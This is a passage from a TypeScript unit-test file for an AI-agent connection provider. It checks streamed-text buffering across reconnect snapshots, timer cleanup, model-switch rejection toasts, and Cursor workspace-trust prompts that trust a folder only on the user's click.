      expect(liveText()).toBe("hello ")
    } finally {
      vi.useRealTimers()
    }
  })

  it("promotes queued text before a completed gap snapshot", async () => {
    const handlers = await mountStreamingOwner()
    const { useConversationRuntimeStore, resetConversationRuntimeStore } =
      await import("@/stores/conversation-runtime-store")
    resetConversationRuntimeStore()
    const published: string[] = []
    h.actions!.registerLiveSinks(TAB, {
      runtimeConversationId: 42,
      canonical: (message, isLive) => {
        published.push(
          message?.content
            .flatMap((block) => (block.type === "text" ? [block.text] : []))
            .join("") ?? ""
        )
        useConversationRuntimeStore
          .getState()
          .actions.setLiveMessage(42, message, isLive)
      },
    })
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      expect(liveText()).toBe("")

      // The reconnect snapshot was generated after that delta reached the
      // backend, so it already carries the text sitting in our window. Still
      // `prompting`: the turn did not stop because the socket did.
      h.denormalizeSnapshot.mockReturnValue({
        connectionId: "spawned-conn",
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 9,
        activeDelegations: [],
      })
      h.acpGetSessionSnapshot.mockResolvedValue({ event_seq: 9 })
      await act(async () => {
        emitAcpEvent(handlers, {
          seq: 4,
          connection_id: "spawned-conn",
          type: "content_delta",
          text: "later",
        })
        await Promise.resolve()
        await Promise.resolve()
      })

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(published.filter((text) => text === "hello ")).toHaveLength(1)
      const runtime = useConversationRuntimeStore
        .getState()
        .byConversationId.get(42)
      expect(runtime?.localTurns.flatMap((turn) => turn.blocks)).toContainEqual(
        {
          type: "text",
          text: "hello ",
        }
      )
      expect(runtime?.liveMessage).toBeNull()
    } finally {
      vi.useRealTimers()
      resetConversationRuntimeStore()
    }
  })

  it.each([0, 1])(
    "keeps simultaneous live sinks after disposing registration %i",
    async (disposedIndex) => {
      const handlers = await mountStreamingOwner()
      const canonicalTexts: string[][] = [[], []]
      const transcriptTexts: string[][] = [[], []]
      const textOf = (message: LiveMessage | null) =>
        message?.content
          .flatMap((block) => (block.type === "text" ? [block.text] : []))
          .join("") ?? ""
      const disposers = canonicalTexts.map((texts, index) =>
        h.actions!.registerLiveSinks(TAB, {
          canonical: (message) => {
            texts.push(textOf(message))
          },
          transcript: {
            publish: (_frame, message) => {
              transcriptTexts[index]!.push(textOf(message))
            },
            rebuild: (message) => {
              transcriptTexts[index]!.push(textOf(message))
            },
            markCompleting: () => {},
            clear: () => {},
          },
        })
      )
      vi.useFakeTimers()
      try {
        emitAcpEvent(handlers, {
          seq: 2,
          connection_id: "spawned-conn",
          type: "content_delta",
          text: "hello ",
        })
        act(() => {
          vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
        })
        expect(canonicalTexts.map((texts) => texts.at(-1))).toEqual([
          "hello ",
          "hello ",
        ])
        expect(transcriptTexts.map((texts) => texts.at(-1))).toEqual([
          "hello ",
          "hello ",
        ])
        disposers[disposedIndex]!()
        disposers[disposedIndex]!()
        emitAcpEvent(handlers, {
          seq: 3,
          connection_id: "spawned-conn",
          type: "content_delta",
          text: "world",
        })
        act(() => {
          vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
        })
        expect(canonicalTexts[1 - disposedIndex]!.at(-1)).toBe("hello world")
        expect(transcriptTexts[1 - disposedIndex]!.at(-1)).toBe("hello world")
        expect(canonicalTexts[disposedIndex]!.at(-1)).toBe("hello ")
        expect(transcriptTexts[disposedIndex]!.at(-1)).toBe("hello ")
      } finally {
        disposers.forEach((dispose) => dispose())
        vi.useRealTimers()
      }
    }
  )

  it("preserves accepted text and retries a failed gap snapshot without losing buffered events", async () => {
    const handlers = await mountStreamingOwner()
    const published: string[] = []
    h.actions!.registerLiveMessageSink(TAB, (message) => {
      published.push(
        message?.content
          .flatMap((block) => (block.type === "text" ? [block.text] : []))
          .join("") ?? ""
      )
    })
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      h.acpConnect.mockClear()
      h.acpGetSessionSnapshot
        .mockRejectedValueOnce(new Error("temporary snapshot failure"))
        .mockResolvedValue({ event_seq: 3 })
      h.denormalizeSnapshot.mockReturnValue(
        estimatorSnapshotPatch({
          connectionId: "spawned-conn",
          conversationId: 42,
          sessionId: "sess-1",
          status: "prompting",
          eventSeq: 3,
          liveMessage: {
            id: "recovered-live",
            role: "assistant",
            content: [{ type: "text", text: "hello recovered " }],
            startedAt: 0,
          },
        })
      )
      await act(async () => {
        emitAcpEvent(handlers, {
          seq: 4,
          connection_id: "spawned-conn",
          type: "content_delta",
          text: "buffered ",
        })
        await Promise.resolve()
        await Promise.resolve()
      })
      expect(liveText()).toBe("hello ")
      expect(h.store!.getConnection(TAB)?.connectionId).toBe("spawned-conn")
      emitAcpEvent(handlers, {
        seq: 5,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "tail",
      })
      await act(async () => {
        await vi.advanceTimersByTimeAsync(1000)
        h.runAnimationFrame()
        await vi.advanceTimersByTimeAsync(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello recovered buffered tail")
      expect(published.at(-1)).toBe("hello recovered buffered tail")
      expect(h.store!.getConnection(TAB)?.lastAppliedSeq).toBe(5)
      expect(h.acpConnect).not.toHaveBeenCalled()
      emitAcpEvent(handlers, {
        seq: 6,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "!",
      })
      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello recovered buffered tail!")
    } finally {
      vi.useRealTimers()
    }
  })

  it("lands coalesced deltas before a mid-turn snapshot replaces the message", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      expect(liveText()).toBe("")

      // The reconnect snapshot was generated after that delta reached the
      // backend, so it already carries the text sitting in our window. Still
      // `prompting`: the turn did not stop because the socket did.
      h.denormalizeSnapshot.mockReturnValue({
        connectionId: "spawned-conn",
        status: "prompting",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: {
          id: "live-1",
          role: "assistant",
          content: [{ type: "text", text: "hello " }],
          startedAt: 0,
        },
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: false,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 9,
        activeDelegations: [],
        delegatedChildren: [],
      })
      hydrateSnapshot(handlers, {
        event_seq: 9,
      } as unknown as LiveSessionSnapshot)

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello ")
    } finally {
      vi.useRealTimers()
    }
  })

  // …and FLUSH is why that is a flush and not a discard. A snapshot behind
  // our cursor takes the stale branch, which merges selector fields and
  // leaves `liveMessage` alone — so it never redelivers the queued prose, and
  // dropping the queue there would lose it outright. Which branch a snapshot
  // takes isn't knowable at the call site, so the safe move is the one that
  // is correct on both.
  it("keeps coalesced deltas a stale snapshot will not redeliver", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "hello ",
      })
      expect(liveText()).toBe("")

      // eventSeq 1 is behind the cursor the delta above advanced to 2, so
      // this hydrate takes the stale branch. Note it carries no live message
      // of its own — the stale branch would ignore one anyway.
      h.denormalizeSnapshot.mockReturnValue({
        connectionId: "spawned-conn",
        status: "connected",
        sessionId: null,
        modes: null,
        configOptions: null,
        availableCommands: null,
        usage: null,
        liveMessage: null,
        pendingPermission: null,
        pendingAskQuestion: null,
        pendingUserMessage: null,
        promptCapabilities: null,
        selectorsReady: true,
        supportsFork: false,
        configStale: false,
        configStaleKind: null,
        lastError: null,
        eventSeq: 1,
        activeDelegations: [],
        delegatedChildren: [],
      })
      hydrateSnapshot(handlers, {
        event_seq: 1,
      } as unknown as LiveSessionSnapshot)

      // The stale branch merged its latched field and left the turn alone…
      expect(h.store!.getConnection(TAB)?.selectorsReady).toBe(true)
      expect(h.store!.getConnection(TAB)?.status).toBe("prompting")
      // …and the prose that was mid-window is on screen, not dropped.
      expect(liveText()).toBe("hello ")

      act(() => {
        vi.advanceTimersByTime(STREAM_FLUSH_MAX_MS)
      })
      expect(liveText()).toBe("hello ")
    } finally {
      vi.useRealTimers()
    }
  })

  // Removing the entry disarms its window: "no connection, no queue".
  //
  // Asserted on the timer rather than on rendered text, because the text is
  // already defended twice over — `status_changed` flushes before it applies
  // `prompting`, and the out-of-turn guard drops a batch for a connection
  // that isn't prompting — so a leak would have to thread between both to
  // show up on screen. The invariant is the thing worth pinning: context keys
  // are REUSED (close a tab mid-turn and reopen it and the next connection is
  // handed the same `conv-<id>-<agent>-<folder>` string), and a window that
  // outlives its connection is a dispatch aimed at whoever holds the key up
  // to STREAM_FLUSH_MAX_MS later. Cheap to keep impossible; unpleasant to
  // rediscover from a duplicated paragraph in someone's reply.
  it("disarms a removed connection's flush window", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "from the turn that was closed",
      })
      expect(liveText()).toBe("")
      expect(vi.getTimerCount()).toBe(idle + 1)

      await act(async () => {
        await h.actions!.disconnect(TAB)
      })
      expect(h.store!.getConnection(TAB)).toBeUndefined()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })

  // Settling a connection the backend has forgotten is the one turn-ending
  // path that dispatches STATUS_CHANGED directly instead of going through the
  // event handler, so nothing else drains the queue — and the moment the
  // entry reads `disconnected` the out-of-turn guard drops the batch. The
  // last thing the agent managed to say should still be on screen.
  it("lands what was mid-window when a connection is settled as gone", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "last words",
      })
      expect(liveText()).toBe("")

      // Pressing Stop on a connection the backend no longer holds.
      h.acpCancel.mockRejectedValueOnce(new Error("Connection not found"))
      await act(async () => {
        await h.actions!.cancel(TAB)
      })

      expect(h.store!.getConnection(TAB)?.status).toBe("disconnected")
      expect(liveText()).toBe("last words")
    } finally {
      vi.useRealTimers()
    }
  })

  // The same rule on a different removal. `DELEGATION_CHILD_DETACH` drops an
  // entry too, and it is why the discard is derived from the reducer's result
  // rather than from a list of action types: closing the work-task transcript
  // dialog on a streaming sub-agent must not leave a window armed either, and
  // nobody should have to remember to extend a list to get that.
  it("disarms a detached delegation child's flush window", async () => {
    const CHILD = "task-conn-1"
    await mountProvider()
    act(() => {
      h.actions!.attachDelegationChild({
        connectionId: CHILD,
        parentConnectionId: CHILD,
        parentToolUseId: "work-task-9",
        agentType: "claude_code",
        hydrate: false,
      })
    })
    const child = latestAttachHandlers()
    emitAcpEvent(child, {
      seq: 1,
      connection_id: CHILD,
      type: "status_changed",
      status: "prompting",
    })

    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(child, {
        seq: 2,
        connection_id: CHILD,
        type: "content_delta",
        text: "sub-agent, mid-sentence",
      })
      expect(vi.getTimerCount()).toBe(idle + 1)

      act(() => {
        h.actions!.detachDelegationChild(CHILD)
      })
      expect(h.store!.getConnection(CHILD)).toBeUndefined()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })

  // …and the same on unmount. This suite runs the attach transport, which is
  // the one whose windows used to survive: the legacy `acp://event` listener
  // effect owned the cleanup, and it returns early — before registering any —
  // for exactly the transports that stream through attach subscriptions.
  it("drops every armed window when the provider unmounts", async () => {
    const handlers = await mountStreamingOwner()
    vi.useFakeTimers()
    try {
      const idle = vi.getTimerCount()
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "content_delta",
        text: "mid-sentence",
      })
      expect(vi.getTimerCount()).toBe(idle + 1)

      // RTL's `cleanup` unmounts inside its own `act`, and clears its
      // registry afterwards — so the suite's auto-cleanup is a no-op here.
      cleanup()
      expect(vi.getTimerCount()).toBe(idle)
    } finally {
      vi.useRealTimers()
    }
  })
})

describe("AcpConnectionsProvider Grok cross-agent-type model switch", () => {
  function grokModelOptions(current: string): SessionConfigOptionInfo[] {
    return [
      {
        id: "model",
        name: "Model",
        category: "model",
        kind: {
          type: "select",
          current_value: current,
          options: [
            { value: "grok-4.5", name: "Grok 4.5" },
            { value: "grok-composer-2.5-fast", name: "Composer 2.5" },
          ],
          groups: [],
        },
      },
    ]
  }

  async function connectGrokOwner(): Promise<AttachHandlers> {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "grok",
      enabled: true,
      available: true,
      installed_version: "0.2.103",
      host_tools_agent_mode: false,
      is_acp_adapter: false,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "grok", "/tmp/x", "sess-1")
    })
    return latestAttachHandlers()
  }

  it("applies a mid-turn config_option_update while the turn is still prompting", async () => {
    // codex-acp ≥1.1.8 flips `collaboration_mode` back to the default IN THE
    // MIDDLE of a turn once the user approves a plan review, then keeps
    // streaming the implementation under the same session/prompt. The selector
    // must follow — this is metadata, not agent output, so the out-of-turn
    // guards that drop tool calls / deltas must not touch it.
    const handlers = await connectGrokOwner()

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "status_changed",
      status: "prompting",
    })
    expect(h.store!.getConnection(TAB)!.status).toBe("prompting")

    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-composer-2.5-fast"),
    })

    const conn = h.store!.getConnection(TAB)!
    expect(conn.status).toBe("prompting")
    expect(conn.configOptions?.[0]?.kind.current_value).toBe(
      "grok-composer-2.5-fast"
    )
  })

  it("reverts the optimistic pick, toasts the localized verdict, and keeps the attempted preference", async () => {
    const handlers = await connectGrokOwner()

    // Composer selector arrives with grok-4.5 active.
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    expect(
      h.store!.getConnection(TAB)!.configOptions?.[0]?.kind.current_value
    ).toBe("grok-4.5")

    // User optimistically switches to the cross-agent-type Composer model.
    vi.mocked(saveConfigPreference).mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    // Optimistic: the selector shows the pick and the preference is persisted.
    expect(
      h.store!.getConnection(TAB)!.configOptions?.[0]?.kind.current_value
    ).toBe("grok-composer-2.5-fast")
    expect(saveConfigPreference).toHaveBeenCalledTimes(1)
    expect(saveConfigPreference).toHaveBeenCalledWith(
      "grok",
      "model",
      "grok-composer-2.5-fast"
    )

    // Backend rejects the switch mid-conversation: it re-emits the authoritative
    // options (revert) followed by the coded, recoverable error.
    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "error",
      message: "Cannot switch to that model in an existing conversation.",
      agent_type: "grok",
      code: "grok_model_switch_incompatible_agent",
      terminal: false,
    })

    const conn = h.store!.getConnection(TAB)!
    // The selector snapped back to the model actually in effect.
    expect(conn.configOptions?.[0]?.kind.current_value).toBe("grok-4.5")
    // The coded error is localized (the useTranslations mock echoes the key) —
    // NOT the raw fallback message — and, being the verdict on a click, it is
    // a toast: nothing is left standing in the composer dock afterwards.
    expect(h.toastWarning).toHaveBeenCalledWith(
      expect.stringMatching(/^backendErrors\.grokModelSwitchIncompatibleAgent/),
      expect.objectContaining({
        id: "acp-error:spawned-conn:grok_model_switch_incompatible_agent",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({
        key: "acp-error:spawned-conn:grok_model_switch_incompatible_agent",
        level: "warning",
        message: expect.stringMatching(
          /^backendErrors\.grokModelSwitchIncompatibleAgent/
        ),
      })
    )
    expect(conn.error).toBeNull()
    // The attempted model stays the saved preference (no revert of the persisted
    // choice), so a fresh session lands on Composer where the switch succeeds.
    expect(saveConfigPreference).toHaveBeenCalledTimes(1)
  })

  it("points an outdated agent runtime at its settings, with the backend's instructions", async () => {
    h.acpGetAgentStatus.mockResolvedValue({
      agent_type: "pi",
      enabled: true,
      available: true,
      installed_version: "0.0.34",
      host_tools_agent_mode: false,
      is_acp_adapter: true,
    })
    await mountProvider()
    await act(async () => {
      await h.actions!.connect(TAB, "pi", "/tmp/x", "sess-1")
    })
    const handlers = latestAttachHandlers()
    h.toastError.mockClear()
    const instructions =
      "Pi is too old for this version of Codeg, which needs Pi 0.84.4 or newer."
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "error",
      message: instructions,
      agent_type: "pi",
      code: "agent_runtime_outdated",
      terminal: true,
    })

    expect(h.toastError).toHaveBeenCalledTimes(1)
    const [title, options] = h.toastError.mock.calls[0] as [
      string,
      {
        description?: string
        action?: { label: string; onClick: () => void }
      },
    ]
    expect(title).toBe("backendErrors.agentRuntimeOutdated(agent=Pi)")
    expect(options.description).toBe(instructions)
    expect(options.action?.label).toBe("§actions.openAgentsSettings")
    act(() => options.action!.onClick())
    expect(h.openSettingsWindow).toHaveBeenCalledWith("agents", {
      agentType: "pi",
    })
  })

  describe("Cursor refusing a folder it does not trust", () => {
    const FOLDER = "/private/tmp/my proj"

    async function refusedCursorConnection() {
      h.acpGetAgentStatus.mockResolvedValue({
        agent_type: "cursor",
        enabled: true,
        available: true,
        installed_version: "2026.12.14-b001b4d",
        host_tools_agent_mode: false,
        is_acp_adapter: false,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/my proj", "sess-1")
      })
      const handlers = latestAttachHandlers()
      h.toastError.mockClear()
      h.toastInfo.mockClear()
      // What the backend's `AcpError::CursorWorkspaceTrustRequired` ends the
      // handshake with: the event, then the error status.
      emitAcpEvent(handlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "error",
        message: `Cursor workspace trust required: ${FOLDER}`,
        agent_type: "cursor",
        code: "cursor_workspace_trust_required",
      })
      emitAcpEvent(handlers, {
        seq: 2,
        connection_id: "spawned-conn",
        type: "status_changed",
        status: "error",
      })
      expect(h.toastError).toHaveBeenCalledTimes(1)
      const [title, options] = h.toastError.mock.calls[0] as [
        string,
        {
          id?: string
          description?: string
          action?: { label: string; onClick: () => void }
        },
      ]
      return { title, options }
    }

    /** Let the click's trust write and the reconnect after it run out. */
    async function settle() {
      for (let i = 0; i < 3; i++) {
        await act(async () => {
          await new Promise((r) => setTimeout(r, 0))
        })
      }
    }

    it("names the folder, says what trusting allows, and trusts only on the click", async () => {
      const { title, options } = await refusedCursorConnection()

      expect(title).toBe(
        "backendErrors.cursorWorkspaceTrustRequired(agent=Cursor,path=/private/tmp/my proj)"
      )
      expect(h.tCalls).toContainEqual([
        "backendErrors.cursorWorkspaceTrustRequired",
        expect.objectContaining({ path: FOLDER }),
      ])
      expect(options.description).toBe(
        "backendErrors.cursorWorkspaceTrustRequiredDetail(agent=Cursor)"
      )
      expect(options.action?.label).toBe("§actions.trustFolder")
      // codeg never trusts a folder on its own.
      expect(h.acpCursorTrustWorkspace).not.toHaveBeenCalled()

      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()
      h.acpConnect.mockResolvedValue("respawned-conn")
      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastDismiss).toHaveBeenCalledWith(
        "acp-error:spawned-conn:cursor_workspace_trust_required"
      )
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({
          description: "cursorTrust.reconnecting(agent=Cursor)",
        })
      )
      // The refused session is opened again, with the same parameters.
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      expect(h.acpConnect.mock.calls[0]?.slice(0, 3)).toEqual([
        "cursor",
        "/tmp/my proj",
        "sess-1",
      ])
    })

    it("does not restart a surface that has moved on", async () => {
      const { options } = await refusedCursorConnection()
      // The user reconnected some other way before clicking.
      h.acpConnect.mockResolvedValue("respawned-conn")
      await act(async () => {
        await h.actions!.reconnect(TAB)
      })
      h.acpConnect.mockClear()
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({ description: "§cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("reopens a still-open surface after the backend collected the refused connection", async () => {
      // Web and remote desktop: the backend tears the refused connection down
      // and the attach stream reports it gone before the user clicks.
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
        latestAttachHandlers().onDetached("connection_gone")
      })
      expect(h.store!.getConnection(TAB)).toBeUndefined()
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()
      h.acpConnect.mockResolvedValue("respawned-conn")

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({
          description: "cursorTrust.reconnecting(agent=Cursor)",
        })
      )
      expect(h.acpConnect).toHaveBeenCalledTimes(1)
      expect(h.acpConnect.mock.calls[0]?.slice(0, 3)).toEqual([
        "cursor",
        "/tmp/my proj",
        "sess-1",
      ])
    })

    it("does not reopen a surface that closed after the backend collected it", async () => {
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set())
        latestAttachHandlers().onDetached("connection_gone")
      })
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({ description: "§cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("does not reopen a collected surface that has since asked for another folder", async () => {
      const { options } = await refusedCursorConnection()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
        latestAttachHandlers().onDetached("connection_gone")
      })
      // The draft moved to another folder, and that connection went too.
      h.acpConnect.mockResolvedValue("other-conn")
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/other")
      })
      act(() => {
        latestAttachHandlers().onDetached("connection_gone")
      })
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({ description: "§cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("does not reopen another agent the surface switched to while the refused one was opening", async () => {
      h.acpGetAgentStatus.mockResolvedValue({
        agent_type: "cursor",
        enabled: true,
        available: true,
        installed_version: "2026.12.14-b001b4d",
        host_tools_agent_mode: false,
        is_acp_adapter: false,
      })
      await mountProvider()
      await act(async () => {
        await h.actions!.connect(TAB, "cursor", "/tmp/my proj", "sess-1")
      })
      const cursorHandlers = latestAttachHandlers()
      act(() => {
        h.actions!.registerOpenTabKeys(new Set([TAB]))
      })
      // The draft switches to Codex; its preflight is still pending when
      // Cursor's refusal arrives.
      let releasePreflight!: () => void
      h.acpGetAgentStatus.mockImplementationOnce(
        () =>
          new Promise((resolve) => {
            releasePreflight = () =>
              resolve({
                agent_type: "codex",
                enabled: true,
                available: true,
                installed_version: "1.0.0",
                host_tools_agent_mode: false,
                is_acp_adapter: false,
              })
          })
      )
      let switched!: Promise<void>
      act(() => {
        switched = h.actions!.connect(TAB, "codex", "/tmp/my proj")
      })
      h.toastError.mockClear()
      emitAcpEvent(cursorHandlers, {
        seq: 1,
        connection_id: "spawned-conn",
        type: "error",
        message: `Cursor workspace trust required: ${FOLDER}`,
        agent_type: "cursor",
        code: "cursor_workspace_trust_required",
      })
      const options = (
        h.toastError.mock.calls[0] as [
          string,
          { action?: { label: string; onClick: () => void } },
        ]
      )[1]
      act(() => {
        cursorHandlers.onDetached("connection_gone")
      })
      h.acpConnect.mockResolvedValue("codex-conn")
      releasePreflight()
      await act(async () => {
        await switched
      })
      if (h.store!.getConnection(TAB)) {
        act(() => {
          latestAttachHandlers().onDetached("connection_gone")
        })
      }
      h.acpCursorTrustWorkspace.mockResolvedValue(FOLDER)
      h.acpConnect.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.acpCursorTrustWorkspace).toHaveBeenCalledWith(FOLDER)
      expect(h.toastInfo).toHaveBeenCalledWith(
        "cursorTrust.trusted(agent=Cursor,path=/private/tmp/my proj)",
        expect.objectContaining({ description: "§cursorTrust.sendAgain" })
      )
      expect(h.acpConnect).not.toHaveBeenCalled()
    })

    it("reports a trust write that failed, and reconnects nothing", async () => {
      const { options } = await refusedCursorConnection()
      h.acpCursorTrustWorkspace.mockRejectedValue(
        new Error("create /home/me/.cursor/projects/x failed: read-only")
      )
      h.acpConnect.mockClear()
      h.toastError.mockClear()

      act(() => options.action!.onClick())
      await settle()

      expect(h.toastError).toHaveBeenCalledWith(
        "cursorTrust.failed(path=/private/tmp/my proj)",
        expect.objectContaining({
          description: "create /home/me/.cursor/projects/x failed: read-only",
        })
      )
      expect(h.toastInfo).not.toHaveBeenCalled()
      expect(h.acpConnect).not.toHaveBeenCalled()
    })
  })

  it("reports a rejected pick, and only when the backend says so", async () => {
    // The backend owns the request↔answer correlation (`ConfigOptionRejected`):
    // `acpSetConfigOption` resolves once the command is merely QUEUED, and the
    // resulting option list is broadcast as an ordinary update — so this side
    // must never try to infer a verdict from an option snapshot.
    const handlers = await connectGrokOwner()
    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    h.toastWarning.mockClear()
    await act(async () => {
      await h.actions!.setConfigOption(TAB, "model", "grok-composer-2.5-fast")
    })
    // The pick alone reports nothing — the agent may still honour it.
    expect(h.toastWarning).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 2,
      connection_id: "spawned-conn",
      type: "config_option_rejected",
      config_id: "model",
      option_name: "Model",
      requested: "Composer 2.5",
      actual: "Grok 4.5",
      requested_value: "composer-2.5",
      actual_value: "grok-4.5",
    })
    emitAcpEvent(handlers, {
      seq: 3,
      connection_id: "spawned-conn",
      type: "session_config_options",
      config_options: grokModelOptions("grok-4.5"),
    })

    expect(h.toastWarning).toHaveBeenCalledTimes(1)
    // The useTranslations mock echoes the key, so the message itself is the key.
    expect(h.toastWarning).toHaveBeenCalledWith(
      expect.stringMatching(/^configOptionAdjusted/),
      expect.objectContaining({
        id: "acp-config-adjusted:spawned-conn:model",
      })
    )
    expect(h.recordAlert).toHaveBeenCalledWith(
      expect.objectContaining({
        key: "acp-config-adjusted:spawned-conn:model",
        level: "warning",
      })
    )
  })

  it("raises a notice as a notification kept in the alert list, and stores nothing", async () => {
    // A notice is fire-and-forget advisory text. It used to be mirrored into
    // the failure table as well, so every warning showed twice at once — a
    // toast AND an amber strip under the composer (then a bogus "Recovered"
    // line). Now it is a toast, and — for a warning or an error — its entry in
    // the status-bar alert list, where it can be read again once the toast is
    // gone. Text is adapter-authored and shown verbatim — unlike the localized
    // `configOptionAdjusted` above.
    const handlers = await connectGrokOwner()
    h.toastWarning.mockClear()
    h.toastError.mockClear()
    h.toastInfo.mockClear()
    h.recordAlert.mockClear()
    h.tCalls = []

    emitAcpEvent(handlers, {
      seq: 1,
      connection_id: "spawned-conn",
      type: "session_notice",
      notice: {
        severity: "info",
        title: "Model rerouted",
        description: "Switched from gpt-6-astra to gpt-5.6-sol (capacity).",
      },
    })
    // The title leads with the agent (the mock echoes the key; the values
    // prove what it was built from), the description rides as its own line.
    expect(h.toastInfo).toHaveBeenCalledWith(
      expect.stringMatching(/^noticeTitle/),
      expect.objectContaining({
        id: "acp-notice:spawned-conn:info:Model rerouted",
        description: "Switched from gpt-6-astra to gpt-5.6-sol (capacity).",
      })
    )
    expect(h.tCalls).toContainEqual([
      "noticeTitle",
      { agent: "Grok", title: "Model rerouted" },
    ])
    // An FYI has nothing to come back to: toast only.
    expect(h.recordAlert).not.toHaveBeenCalled()

    emitAcpEvent(handlers, {
      seq: 2,
